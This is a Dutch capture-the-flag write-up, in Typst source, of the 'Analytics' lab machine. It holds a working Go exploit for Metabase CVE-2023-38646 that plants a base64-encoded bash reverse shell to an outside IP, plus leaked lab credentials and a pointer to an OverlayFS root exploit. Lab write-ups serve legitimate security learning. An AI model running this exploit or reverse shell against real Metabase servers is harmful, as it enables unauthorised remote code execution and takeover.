#import "/template.typ": article

#document(
  "/writeups/analytics.html",
  title: "Analytics",
  date: datetime(year: 2023, month: 10, day: 13),
  keywords: ("linux", "easy"),
)[
  #show: article

  Kijkend naar de website die draait worden de volgende domeinen achterhaald:

  - `analytical.htb`, Simpele company-pagina.
  - `data.analytical.htb`, Login pagina voor metabase. Metabase is een tool om
    diagrammen te maken op basis van database data.

  = CVE-2023-38646

  Wanneer ik deze
  #link("https://blog.assetnote.io/2023/07/22/pre-auth-rce-metabase/")[blog]
  volg dan is er te lezen dat na een setup sommige data nog steeds zichtbaar is.
  Een call naar `data.analytical.htb/api/session/properties` en onder andere de
  `setup-token` komt terug.


  ```
  setup-token: "249fa03d-fd94-4d5b-b94f-b4ebf3df681f"
  ```

  == Custom script

  Voor RCE een custom script gemaakt:

  ```go
  package main

  import (
          "bytes"
          b64 "encoding/base64"
          "fmt"
          "io"
          "net/http"
          "strings"
  )

  func main() {
          payload := b64.StdEncoding.EncodeToString([]byte("bash -i >&/dev/tcp/10.10.14.134/9001 0>&1   "))
          payload = strings.Replace(payload, "=", "", 5)
          javascript := "java.lang.Runtime.getRuntime().exec('bash -c {echo," + payload + "}|{base64,-d}|{bash,-i}')"
          exploit := strings.Join([]string{
                  "zip:/app/metabase.jar!/sample-database.db;",
                  "MODE=MSSQLServer;",
                  "TRACE_LEVEL_SYSTEM_OUT=1\\\\;",
                  "CREATE TRIGGER freckles BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\\n",
                  javascript,
                  "\\n$$--=x\\\\;",
          }, "")

          client := &http.Client{}
          url := "http://data.analytical.htb/api/setup/validate"

          var jsonData = []byte(`{
      "token": "249fa03d-fd94-4d5b-b94f-b4ebf3df681f",
      "details": {
          "is_on_demand": false,
          "is_full_sync": false,
          "is_sample": false,
          "cache_ttl": null,
          "refingerprint": false,
          "auto_run_queries": true,
          "schedules": {},
          "details": {
              "db": "` + exploit + `",
              "advanced-options": false,
              "ssl": true
          },
          "name": "an-sec-research-team",
          "engine": "h2"
      }
    }`)

          request, error := http.NewRequest("POST", url, bytes.NewBuffer(jsonData))
          request.Header.Add("Content-Type", "application/json")
          println(string(jsonData))

          response, error := client.Do(request)
          if error != nil {
                  panic(error)
          }

          defer response.Body.Close()

          fmt.Println("status:", response.Status)
          body, _ := io.ReadAll(response.Body)
          fmt.Println("body", string(body))
  }

  ```

  = Foothold

  Met de RCE komen we terecht in een docker container, hier staat in de env-vars
  wel het volgende:

  ```
  META_USER=metalytics
  META_PASS=An4lytics_ds20223#
  ```

  Deze data lijkt te werken voor SSH.

  ```
  Last login: Wed Oct 11 18:40:20 2023 from 10.10.14.121
  metalytics@analytics:~$
  ```

  = PrivEsc

  De ubuntu versie die draait is vatbaar voor CVE-2023-2640 wat een bug in
  overlayFS is, #link(
    "https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability",
  )[meer info]. Een kleine poc van github later en ik heb een root shell.
]
